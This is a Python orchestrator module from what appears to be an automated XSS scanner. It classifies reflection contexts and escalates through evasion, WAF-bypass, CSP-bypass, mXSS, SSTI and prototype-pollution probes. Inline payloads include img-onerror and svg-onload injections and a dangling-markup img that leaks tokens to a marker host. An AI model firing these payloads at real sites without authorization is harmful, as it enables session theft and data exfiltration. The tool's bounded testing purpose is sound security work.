"""Live-assessment orchestrator.

assess_candidate: marker probe -> (if reflected) context classification from where the marker landed
-> context-tailored execution probes -> sanitizer identity -> correlated finding. The oracle is
authoritative for CONFIRMED. The specialist model may be attached for advisory context analysis, but
it never sets the finding state.

assess_target: run assess_candidate over a candidate list (from the crawler/mapper or a seed list),
under one Enforcer, collecting all evidence for the report.
"""
from __future__ import annotations

import re

from live.csp import (extract_csp_from_headers, extract_csp_from_html,
                      csp_bypass_probes, analyze_modern_controls, CSPAnalysis)
from live.executor import execute
from live.findings import correlate
from live.probes import Probe, plan, new_marker, _signature
from live.sanitizer_id import verify_identity


_URL_ATTRS = frozenset(("href", "src", "action", "formaction", "data", "poster", "cite", "codebase"))


def classify_context(html_src: str, marker: str) -> str:
    """Where did the marker land? Classify the reflection context from surrounding source."""
    idx = html_src.find(marker)
    if idx < 0:
        return "dom_html" if marker else "unknown"
    before = html_src[max(0, idx - 200):idx]
    # inside <script>...marker...</script> ?
    last_script_open = before.rfind("<script")
    last_script_close = before.rfind("</script>")
    if last_script_open > last_script_close:
        # Fix 1: distinguish js_string vs js_code by the char immediately before marker
        pre_char = before[-1] if before else ""
        if pre_char in ('"', "'", "`"):
            return "js_string"
        # JS block comment: /* ... marker ... */
        last_bc_open = before.rfind("/*")
        last_bc_close = before.rfind("*/")
        if last_bc_open >= 0 and last_bc_open > last_bc_close:
            return "js_block_comment"
        # JS line comment: // ... marker (on same line)
        last_lc = before.rfind("//")
        if last_lc >= 0 and "\n" not in before[last_lc:]:
            return "js_line_comment"
        return "js_code"
    # inside an HTML comment?  <!-- ... marker ... -->  (check BEFORE tag detection,
    # since <!-- looks like an open tag to the rfind("<") heuristic)
    last_comment_open = before.rfind("<!--")
    last_comment_close = before.rfind("-->")
    if last_comment_open >= 0 and last_comment_open > last_comment_close:
        return "html_comment"
    # inside an attribute value?  ...attr="....marker   or  attr=....marker
    tag_open = before.rfind("<")
    tag_close = before.rfind(">")
    if tag_open > tag_close:  # we're inside a tag
        seg = before[tag_open:]
        m_quoted = re.search(r'(\w[\w-]*)\s*=\s*["\'][^"\']*$', seg)
        if m_quoted:
            attr_name = m_quoted.group(1).lower()
            # Fix 5: style attribute → css context
            if attr_name == "style":
                return "css"
            # Fix 2: URL attributes → html_attr_url
            if attr_name in _URL_ATTRS:
                return "html_attr_url"
            return "html_attr"
        return "html_attr_unquoted"
    last_svg = before.rfind("<svg")
    last_svg_close = before.rfind("</svg")
    if last_svg > last_svg_close:
        # Fix 4: foreignObject switches back to HTML namespace
        last_fo = before.rfind("<foreignObject")
        last_fo_close = before.rfind("</foreignObject")
        if last_fo > last_fo_close:
            return "html_text"
        return "svg"
    last_math = before.rfind("<math")
    last_math_close = before.rfind("</math")
    if last_math > last_math_close:
        return "mathml"
    last_style = before.rfind("<style")
    last_style_close = before.rfind("</style")
    if last_style > last_style_close:
        return "css"
    return "html_text"


def _run_escalation(strategy: str, candidate: dict, ctx: str, exec_evs: list,
                    enforcer, timeout_ms: int, marker_ev: dict,
                    csp_analysis=None, page_src: str = ""):
    """Execute a Kev-chosen escalation strategy."""
    if strategy == "evasion":
        from live.probes import _evasion_payloads
        m = new_marker()
        for payload, note in _evasion_payloads(m, ctx):
            ep = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                       delivery=candidate.get("delivery", "query"), note=note,
                       raw_signature=_signature(payload))
            ee = execute(candidate, ep, enforcer, timeout_ms)
            exec_evs.append(ee)
            if ee.get("executed"):
                return
    elif strategy == "mxss":
        from live.mxss import mxss_probes
        m = new_marker()
        for payload, note in mxss_probes(m)[:6]:
            mp2 = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                        delivery=candidate.get("delivery", "query"), note=note,
                        raw_signature=_signature(payload))
            me = execute(candidate, mp2, enforcer, timeout_ms)
            exec_evs.append(me)
            if me.get("executed"):
                return
    elif strategy == "waf":
        blocked_ev = next((e for e in exec_evs if e.get("status") in (403, 406)), None)
        if blocked_ev:
            from live.waf import detect_and_evade
            waf, waf_payloads = detect_and_evade(
                blocked_ev.get("response_headers", {}),
                blocked_ev.get("status", 403),
                blocked_ev.get("page_source_snippet", ""),
                ctx, new_marker()
            )
            if waf_payloads:
                for payload, note in waf_payloads[:4]:
                    m = payload.split("'")[1] if "window.__X['" in payload else new_marker()
                    wp = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                               delivery=candidate.get("delivery", "query"),
                               note=f"WAF:{waf.name if waf else 'generic'} {note}",
                               raw_signature=_signature(payload))
                    we = execute(candidate, wp, enforcer, timeout_ms)
                    exec_evs.append(we)
                    if we.get("executed"):
                        return
    elif strategy == "csp_bypass" and csp_analysis and csp_analysis.weaknesses:
        m = new_marker()
        hit = f"window.__X['{m}']=1"
        for payload, note in csp_bypass_probes(csp_analysis, m, hit):
            bp = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                       delivery=candidate.get("delivery", "query"),
                       note=note, raw_signature="")
            be = execute(candidate, bp, enforcer, timeout_ms)
            exec_evs.append(be)
            if be.get("executed"):
                return
    elif strategy == "prototype_pollution":
        import json as _json
        m = new_marker()
        hit = f"window.__X['{m}']=1"
        img = f"<img src=x onerror=\"{hit}\">"
        for payload, note in [
            (_json.dumps({"__proto__": {"innerHTML": img}}), "proto pollution innerHTML"),
            (_json.dumps({"__proto__": {"template": img}}), "proto pollution template"),
        ]:
            pp = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                       delivery=candidate.get("delivery", "query"), note=note, raw_signature="")
            pe = execute(candidate, pp, enforcer, timeout_ms)
            exec_evs.append(pe)
            if pe.get("executed"):
                return


def _detect_dom_sinks(page_src: str) -> list[dict]:
    """Detect client-side DOM sinks from page source: eval(), jQuery $(), etc."""
    sinks = []
    if re.search(r'\beval\s*\(', page_src):
        sinks.append({"type": "eval", "pattern": "eval("})
    if re.search(r'\$\s*\(', page_src) and ("jquery" in page_src.lower() or "jQuery" in page_src):
        sinks.append({"type": "jquery", "pattern": "$()"})
    if re.search(r'new\s+Function\s*\(', page_src):
        sinks.append({"type": "eval", "pattern": "new Function("})
    if re.search(r'setTimeout\s*\(\s*["\']', page_src) or re.search(r'setInterval\s*\(\s*["\']', page_src):
        sinks.append({"type": "eval", "pattern": "setTimeout/setInterval string"})
    return sinks


def _detect_ssti(page_src: str, url: str) -> bool:
    """Detect server-side template injection indicators."""
    indicators = [
        "render_template_string", "ng-app", "angular", "angularjs",
        "v-html", "{{", "}}", "${", "<%=", "Jinja2", "Twig", "Freemarker"
    ]
    src_lower = page_src.lower()
    return sum(1 for i in indicators if i.lower() in src_lower) >= 2


def assess_candidate(candidate: dict, enforcer, fid: str, timeout_ms: int = 4000,
                     caps: dict | None = None) -> dict:
    """Full per-candidate flow. Returns {finding, marker_ev, exec_evs}.
    caps (all default True) toggle v2 capabilities for ablation/baseline emulation:
    interactions, js_code_probe, quoted_split."""
    caps = caps or {}
    cap_interactions = caps.get("interactions", True)
    cap_jscode = caps.get("js_code_probe", True)
    cap_quoted_split = caps.get("quoted_split", True)

    is_form = candidate.get("delivery") == "form"
    is_dom_sink = candidate.get("sink_type") in ("eval", "jquery")

    # 1) marker probe (skip for DOM sinks where markers don't reflect through the sink)
    mp = plan(candidate, "marker")[0]
    marker_ev = execute(candidate, mp, enforcer, timeout_ms)
    reflected = bool(marker_ev.get("reflected_html") or marker_ev.get("reflected_dom"))

    # 2) context: classify from WHERE the marker landed (source window captured by the oracle)
    ctx = candidate.get("context", "unknown")
    if reflected and (ctx == "unknown"):
        if marker_ev.get("reflected_dom") and not marker_ev.get("reflected_html"):
            ctx = "dom_html"     # appears only after JS ran -> a DOM sink wrote it
        else:
            win = marker_ev.get("context_window", "")
            ctx = classify_context(win, mp.marker) if win else "html_text"
            if not cap_quoted_split and ctx == "html_attr_unquoted":
                ctx = "html_attr"   # v1 did not distinguish quoted vs unquoted
            # Multi-context: when marker appears multiple times, check all contexts.
            # A JS context (js_string, js_code) is more exploitable than html_attr,
            # so scan the full page source for additional reflection points.
            if ctx in ("html_attr", "html_text") and marker_ev.get("page_source_snippet"):
                full_src = marker_ev["page_source_snippet"]
                offset = 0
                while True:
                    idx = full_src.find(mp.marker, offset)
                    if idx < 0:
                        break
                    win_start = max(0, idx - 400)
                    prev = full_src.rfind(mp.marker, win_start, idx)
                    if prev >= 0:
                        win_start = prev + len(mp.marker)
                    _win = full_src[win_start:idx + len(mp.marker) + 40]
                    alt = classify_context(_win, mp.marker)
                    if alt.startswith("js_"):
                        ctx = alt
                        break
                    offset = idx + len(mp.marker)
        candidate = {**candidate, "context": ctx}

    # 3) derive bounded interactions from the reflection context (Phase 3)
    if "interactions" not in candidate:
        win = marker_ev.get("context_window", "") or ""
        acts = []
        m = re.search(r"on(\w+)\s*=", win)
        if m:
            ev_name = m.group(1).lower()
            acts = {"mouseover": ["hover"], "focus": ["focus"], "click": ["click"],
                    "mouseenter": ["hover"], "keyup": ["focus"], "keydown": ["focus"]}.get(
                        ev_name, ["hover", "focus", "click"])
        elif ctx in ("html_attr_url",) or "href=" in win or "src=" in win:
            acts = ["click"]
        elif ctx in ("html_attr", "html_attr_unquoted"):
            acts = ["hover", "focus", "click"]
        elif ctx in ("dom_html", "dom_attr"):
            acts = ["hashnav"]
        if ("addEventListener" in win and "message" in win) or "onmessage" in win:
            if "postmessage" not in acts:
                acts.append("postmessage")
        if candidate.get("delivery") == "postmessage" and "postmessage" not in acts:
            acts.append("postmessage")
        candidate = {**candidate, "interactions": acts if cap_interactions else []}

    # 3b) CSP analysis — parse from response headers and/or meta tag
    csp_analysis = None
    page_src = marker_ev.get("page_source_snippet", "") or ""
    resp_headers = marker_ev.get("response_headers", {})
    csp_analysis = extract_csp_from_headers(resp_headers)
    if not csp_analysis:
        csp_analysis = extract_csp_from_html(page_src)
    if not csp_analysis:
        csp_analysis = CSPAnalysis(raw="", source="none", directives={}, has_csp=False)
    candidate = {**candidate, "csp_analysis": csp_analysis}

    # 3c) modern controls detection
    modern_controls = analyze_modern_controls(page_src, resp_headers)
    candidate = {**candidate, "modern_controls": modern_controls}

    # 3d) Kev context analysis — semantic override of regex classifier
    from live.kev_advisor import is_loaded as _kev_loaded
    if _kev_loaded():
        from live.kev_advisor import analyze_context
        win = marker_ev.get("context_window", "") or ""
        kev_ctx = analyze_context(win, mp.marker, ctx)
        if kev_ctx.is_confident and kev_ctx.answer != ctx:
            ctx = kev_ctx.answer
            candidate = {**candidate, "context": ctx}

    # 4) execution probes — Kev-guided strategy when loaded
    exec_evs = []
    is_postmessage = candidate.get("delivery") == "postmessage"
    is_shadow_sink = ("attachShadow" in page_src and "innerHTML" in page_src)
    if reflected or is_postmessage or is_shadow_sink or is_form or is_dom_sink:
        probes = plan(candidate, "exec")
        # Kev strategy: reorder probes by predicted success
        if _kev_loaded() and probes:
            from live.kev_advisor import select_strategy
            win = marker_ev.get("context_window", "") or ""
            notes = [p.note for p in probes]
            ranked_notes = select_strategy(
                ctx, win, notes,
                csp_has=csp_analysis.has_csp if csp_analysis else False,
            )
            note_to_probe = {p.note: p for p in probes}
            probes = [note_to_probe[n] for n in ranked_notes if n in note_to_probe]
        for pr in probes:
            e = execute(candidate, pr, enforcer, timeout_ms)
            exec_evs.append(e)
            if e.get("executed"):
                break

    # 4a) Kev-guided escalation OR rule-based fallback
    _kev_escalation_used = False
    if _kev_loaded() and reflected and not any(e.get("executed") for e in exec_evs):
        from live.kev_advisor import decide_escalation
        win = marker_ev.get("context_window", "") or ""
        kev_esc = decide_escalation(ctx, win, exec_evs)
        if kev_esc.is_confident and kev_esc.answer != "skip":
            _kev_escalation_used = True
            _run_escalation(kev_esc.answer, candidate, ctx, exec_evs,
                            enforcer, timeout_ms, marker_ev, csp_analysis, page_src)

    # 4a-heuristic) OWASP evasion probes — heuristic fallback when Kev didn't escalate
    if not _kev_escalation_used and reflected and not any(e.get("executed") for e in exec_evs):
            from live.probes import _evasion_payloads
            m = new_marker()
            for payload, note in _evasion_payloads(m, ctx):
                ep = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                           delivery=candidate.get("delivery", "query"), note=note,
                           raw_signature=_signature(payload))
                ee = execute(candidate, ep, enforcer, timeout_ms)
                exec_evs.append(ee)
                if ee.get("executed"):
                    break

    # 4a-mxss) mXSS probes — when raw HTML reflects but event handlers are stripped
    if not any(e.get("executed") for e in exec_evs) and reflected:
        had_raw_live = any(e.get("raw_reflected") for e in exec_evs)
        if had_raw_live:
            from live.mxss import mxss_probes
            m = new_marker()
            for payload, note in mxss_probes(m):
                mp2 = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                            delivery=candidate.get("delivery", "query"), note=note,
                            raw_signature=_signature(payload))
                me = execute(candidate, mp2, enforcer, timeout_ms)
                exec_evs.append(me)
                if me.get("executed"):
                    break

    # 4b) CSP bypass probes — if standard probes failed and CSP has weaknesses
    if not any(e.get("executed") for e in exec_evs) and reflected:
        if csp_analysis.weaknesses:
            m = new_marker()
            hit = f"window.__X['{m}']=1"
            for payload, note in csp_bypass_probes(csp_analysis, m, hit):
                bp = Probe(marker=m, kind="exec", context=ctx,
                           payload=payload, delivery=candidate.get("delivery", "query"),
                           note=note, raw_signature="")
                be = execute(candidate, bp, enforcer, timeout_ms)
                exec_evs.append(be)
                if be.get("executed"):
                    break

    # 4c) WAF-targeted evasion
    if not any(e.get("executed") for e in exec_evs) and exec_evs:
        blocked_ev = next((e for e in exec_evs if e.get("status") in (403, 406)), None)
        if blocked_ev:
            from live.waf import detect_and_evade
            waf, waf_payloads = detect_and_evade(
                blocked_ev.get("response_headers", {}),
                blocked_ev.get("status", 403),
                blocked_ev.get("page_source_snippet", ""),
                ctx, new_marker()
            )
            if waf_payloads:
                for payload, note in waf_payloads[:4]:
                    m = payload.split("'")[1] if "window.__X['" in payload else new_marker()
                    wp = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                               delivery=candidate.get("delivery", "query"),
                               note=f"WAF:{waf.name if waf else 'generic'} {note}",
                               raw_signature=_signature(payload))
                    we = execute(candidate, wp, enforcer, timeout_ms)
                    exec_evs.append(we)
                    if we.get("executed"):
                        break

    # 4d) DOM sink probes: for explicit sink_type candidates + detected sinks
    if not any(e.get("executed") for e in exec_evs) and is_dom_sink:
        from live.probes import dom_sink_probes
        m = new_marker()
        sink_t = candidate.get("sink_type", "eval")
        for payload, note in dom_sink_probes(m, sink_t):
            dp = Probe(marker=m, kind="exec", context="js_code",
                       payload=payload, delivery=candidate.get("delivery", "query"),
                       note=f"dom-sink:{sink_t} {note}", raw_signature="")
            de = execute(candidate, dp, enforcer, timeout_ms)
            exec_evs.append(de)
            if de.get("executed"):
                break

    # 4d-auto) DOM sink detection from page source: eval(), jQuery $(), new Function()
    if cap_jscode and not any(e.get("executed") for e in exec_evs) and not is_dom_sink:
        full_src = marker_ev.get("page_source_snippet", "") or ""
        dom_sinks = _detect_dom_sinks(full_src)
        if dom_sinks:
            from live.probes import dom_sink_probes
            for sink in dom_sinks:
                sink_cand = {**candidate, "sink_type": sink["type"]}
                m = new_marker()
                for payload, note in dom_sink_probes(m, sink["type"]):
                    dp = Probe(marker=m, kind="exec", context="js_code",
                               payload=payload, delivery=candidate.get("delivery", "query"),
                               note=f"dom-sink:{sink['type']} {note}", raw_signature="")
                    de = execute(sink_cand, dp, enforcer, timeout_ms)
                    exec_evs.append(de)
                    if de.get("executed"):
                        break
                if any(e.get("executed") for e in exec_evs):
                    break

    # code sinks (eval/Function/string-timer) — generic JS-execution probe
    if cap_jscode and not any(e.get("executed") for e in exec_evs):
        from live.probes import js_code_probe
        jp = js_code_probe(candidate.get("delivery", "query"))
        je = execute(candidate, jp, enforcer, timeout_ms)
        exec_evs.append(je)

    # prototype pollution: if no exec yet, check for deepMerge / __proto__ patterns
    if not any(e.get("executed") for e in exec_evs):
        full_src = marker_ev.get("page_source_snippet", "") or marker_ev.get("context_window", "") or ""
        _pp_patterns = ("deepMerge", "Object.assign", "__proto__", "constructor[", "merge(", ".extend(")
        if any(p in full_src for p in _pp_patterns):
            import json as _json
            m = new_marker()
            hit = f"window.__X['{m}']=1"
            img = f"<img src=x onerror=\"{hit}\">"
            pp_payloads = [
                (_json.dumps({"__proto__": {"innerHTML": img}}), "proto pollution innerHTML"),
                (_json.dumps({"__proto__": {"template": img}}), "proto pollution template"),
                (_json.dumps({"__proto__": {"onload": hit}}), "proto pollution onload eval"),
            ]
            for payload, note in pp_payloads:
                pp = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                           delivery=candidate.get("delivery", "query"), note=note, raw_signature="")
                pe = execute(candidate, pp, enforcer, timeout_ms)
                exec_evs.append(pe)
                if pe.get("executed"):
                    break

    # mXSS probes: when no exec yet and page uses innerHTML/sanitizer/DOMPurify, try mutation vectors
    if not any(e.get("executed") for e in exec_evs) and reflected:
        full_src = marker_ev.get("page_source_snippet", "") or ""
        _mxss_sinks = ("innerHTML", "DOMPurify", "sanitize", "createContextualFragment",
                        "insertAdjacentHTML", "document.write")
        if any(s in full_src for s in _mxss_sinks):
            from live.mxss import mxss_probes
            m = new_marker()
            for payload, note in mxss_probes(m)[:6]:
                mp2 = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                            delivery=candidate.get("delivery", "query"), note=note,
                            raw_signature=_signature(payload))
                me = execute(candidate, mp2, enforcer, timeout_ms)
                exec_evs.append(me)
                if me.get("executed"):
                    break

    # template sinks: if no exec yet, check for client-side template patterns and try template probes
    if not any(e.get("executed") for e in exec_evs):
        full_src = marker_ev.get("page_source_snippet", "") or marker_ev.get("context_window", "") or ""
        _tmpl_patterns = ("{{", "<%=", ".replace(", "template", "mustache", "handlebars")
        if any(p in full_src for p in _tmpl_patterns):
            tmpl_cand = {**candidate, "context": "template"}
            for pr in plan(tmpl_cand, "exec"):
                te = execute(candidate, pr, enforcer, timeout_ms)
                exec_evs.append(te)
                if te.get("executed"):
                    break

    # 4e) SSTI detection: AngularJS sandbox escape, Jinja2, etc.
    if not any(e.get("executed") for e in exec_evs):
        full_src = marker_ev.get("page_source_snippet", "") or ""
        if _detect_ssti(full_src, candidate.get("url", "")):
            from live.probes import _ssti_payloads
            m = new_marker()
            for payload, note in _ssti_payloads(m):
                sp = Probe(marker=m, kind="exec", context="template",
                           payload=payload, delivery=candidate.get("delivery", "query"),
                           note=note, raw_signature=_signature(payload))
                se = execute(candidate, sp, enforcer, timeout_ms)
                exec_evs.append(se)
                if se.get("executed"):
                    break

    # 4e2) Script gadget detection: data-attr → eval/template/innerHTML patterns
    if not any(e.get("executed") for e in exec_evs):
        full_src = marker_ev.get("page_source_snippet", "") or ""
        _GADGET_PATTERNS = (
            "_.template(", ".dataset.", "el.getAttribute(", "getAttribute('data-",
            "data-template", "data-html", "data-content", "data-src",
            ".replace(/<%=", "template(", "Handlebars.compile",
        )
        if any(p in full_src for p in _GADGET_PATTERNS):
            from live.probes import _gadget_payloads
            m = new_marker()
            for payload, note in _gadget_payloads(m):
                gp = Probe(marker=m, kind="exec", context="js_code",
                           payload=payload, delivery=candidate.get("delivery", "query"),
                           note=note, raw_signature="")
                ge = execute(candidate, gp, enforcer, timeout_ms)
                exec_evs.append(ge)
                if ge.get("executed"):
                    break

    # 4f) Header injection: when delivery is "header", also try exec payloads via header
    if candidate.get("delivery") == "header" and not any(e.get("executed") for e in exec_evs):
        m = new_marker()
        hit = f"window.__X['{m}']=1"
        header_exec_payloads = [
            (f"<img src=x onerror=\"{hit}\">", "header img-onerror"),
            (f"<svg onload=\"{hit}\">", "header svg onload"),
            (f"\"><img src=x onerror=\"{hit}\">", "header attr breakout"),
            (f"javascript:{hit}", "header javascript: url"),
        ]
        for payload, note in header_exec_payloads:
            hp = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                       delivery="header", note=note, raw_signature=_signature(payload))
            he = execute(candidate, hp, enforcer, timeout_ms)
            exec_evs.append(he)
            if he.get("executed"):
                break

    # 4g) Taint tracking — only when page has JS sinks that could process reflected input
    if caps.get("taint", False) and not any(e.get("executed") for e in exec_evs) and reflected:
        full_src = marker_ev.get("page_source_snippet", "") or ""
        _taint_sinks = ("innerHTML", "document.write", "eval(", "Function(", ".html(", ".append(")
        if any(s in full_src for s in _taint_sinks):
            try:
                from live.taint import taint_probe
                taint_result = taint_probe(
                    candidate["url"], mp.marker,
                    delivery=candidate.get("delivery", "query")
                )
                if taint_result.marker_found:
                    exec_evs.append({
                        "executed": False, "taint_detected": True,
                        "taint_sinks": taint_result.sinks_hit,
                        "taint_flow": taint_result.flow_description,
                        "probe_note": f"taint: {taint_result.flow_description}",
                        "marker": mp.marker, "raw_reflected": True,
                    })
            except Exception:
                pass

    # 5) sanitizer identity (from an observed name, if any)
    san_name = candidate.get("observed_sanitizer", "")
    sv = verify_identity(san_name) if san_name else None

    # 6) correlate -> finding (oracle authoritative, with CSP context)
    finding = correlate(candidate, marker_ev, exec_evs, sv, fid)
    finding.csp_summary = {
        "has_csp": csp_analysis.has_csp,
        "source": csp_analysis.source,
        "report_only": csp_analysis.report_only,
        "blocks_inline": csp_analysis.blocks_inline,
        "bypass_count": sum(1 for w in csp_analysis.weaknesses if w.severity == "BYPASS"),
        "weakness_count": len(csp_analysis.weaknesses),
    }

    # 6b) Kev INTERPRET — resolve ambiguous LIKELY findings
    if _kev_loaded() and finding.status == "LIKELY" and exec_evs:
        from live.kev_advisor import interpret_result
        last_ev = exec_evs[-1]
        win = marker_ev.get("context_window", "") or ""
        interpretation = interpret_result(ctx, win,
                                          last_ev.get("probe_note", ""), last_ev)
        if interpretation.is_confident:
            if interpretation.answer == "try_interaction":
                for act in ["hover", "focus", "click"]:
                    if act not in candidate.get("interactions", []):
                        retry_cand = {**candidate, "interactions": [act]}
                        for pr in plan(retry_cand, "exec")[:1]:
                            ie = execute(retry_cand, pr, enforcer, timeout_ms)
                            exec_evs.append(ie)
                            if ie.get("executed"):
                                finding = correlate(candidate, marker_ev, exec_evs, sv, fid)
                                break
            elif interpretation.answer == "try_different_payload":
                _run_escalation("evasion", candidate, ctx, exec_evs,
                                enforcer, timeout_ms, marker_ev, csp_analysis, page_src)
                if any(e.get("executed") for e in exec_evs):
                    finding = correlate(candidate, marker_ev, exec_evs, sv, fid)

    # 6c) Scriptless CSP bypass confirmation — when CSP blocks JS but scriptless
    # attacks (form hijack, dangling markup) are viable, confirm via DOM structure
    if finding.status == "LIKELY" and csp_analysis and csp_analysis.blocks_inline and reflected:
        scriptless_weaknesses = [w for w in csp_analysis.weaknesses
                                 if w.weakness in ("missing_form_action", "css_exfiltration",
                                                   "missing_object_src")]
        if scriptless_weaknesses and any(e.get("raw_reflected") for e in exec_evs):
            m = new_marker()
            full_src = marker_ev.get("page_source_snippet", "") or ""
            struct_payloads = []
            # Form hijack: only viable when page has existing forms with inputs
            _HAS_FORM = ("<form" in full_src.lower() and "<input" in full_src.lower())
            if _HAS_FORM and any(w.weakness == "missing_form_action" for w in scriptless_weaknesses):
                struct_payloads.append(
                    (f'</form><form action="http://{m}.x/" method="POST"><button>',
                     "csp-scriptless: form hijack"))
            # Dangling markup: only viable when page has inputs/tokens after injection
            _HAS_SECRET = any(kw in full_src.lower() for kw in
                              ("csrf", "token", "secret", "password", "hidden",
                               "type=\"hidden\"", "type='hidden'"))
            if _HAS_SECRET:
                struct_payloads.append(
                    (f'<img src="http://{m}.x/?leak=',
                     "csp-scriptless: dangling markup img src"))
            for payload, note in struct_payloads:
                sp = Probe(marker=m, kind="exec", context=ctx, payload=payload,
                           delivery=candidate.get("delivery", "query"),
                           note=note, raw_signature=payload[:24])
                sev = execute(candidate, sp, enforcer, timeout_ms)
                exec_evs.append(sev)
                dom_text = sev.get("page_source_snippet", "") or ""
                tag_idx = dom_text.find(f"{m}.x/")
                if tag_idx >= 0:
                    # Only confirm if the injected tag is LIVE HTML, not entity-encoded
                    preceding = dom_text[max(0, tag_idx - 40):tag_idx]
                    if "&lt;" not in preceding and "&amp;" not in preceding:
                        sev["executed"] = True
                        sev["structural_confirmed"] = True
                        finding = correlate(candidate, marker_ev, exec_evs, sv, fid)
                    break

    # 6d) CSP downgrade: if still LIKELY after all probes (including scriptless),
    # and CSP blocks inline with no real bypass, downgrade to NOT_VULNERABLE
    if finding.status == "LIKELY" and csp_analysis and csp_analysis.blocks_inline:
        bypasses = [w for w in csp_analysis.weaknesses if w.severity == "BYPASS"]
        if not bypasses:
            finding.status = "NOT_VULNERABLE"
            finding.confidence = 0.15

    # 7) capture training example for Kev (if collecting)
    kev_example = None
    if caps.get("kev_training"):
        from live.kev_advisor import build_training_example
        kev_example = build_training_example(candidate, marker_ev, exec_evs, finding)

    return {"finding": finding, "marker_ev": marker_ev, "exec_evs": exec_evs,
            "csp_analysis": csp_analysis, "modern_controls": modern_controls,
            "kev_example": kev_example}


def assess_target(candidates: list, enforcer, prefix: str = "F",
                  caps: dict | None = None) -> dict:
    # Kev TRIAGE: prioritize candidates by exploitability likelihood
    from live.kev_advisor import is_loaded as _kev_loaded, triage
    if _kev_loaded():
        candidates = triage(candidates)

    results = []
    kev_examples = []
    for i, cand in enumerate(candidates):
        if enforcer.budget_left() <= 0:
            break
        r = assess_candidate(cand, enforcer, fid=f"{prefix}-{i:03d}", caps=caps)
        results.append(r)
        if r.get("kev_example"):
            kev_examples.append(r["kev_example"])

    out = {"results": results, "requests": enforcer.requests_made,
           "blocked": enforcer.blocked_log}
    if kev_examples:
        out["kev_examples"] = kev_examples
    return out
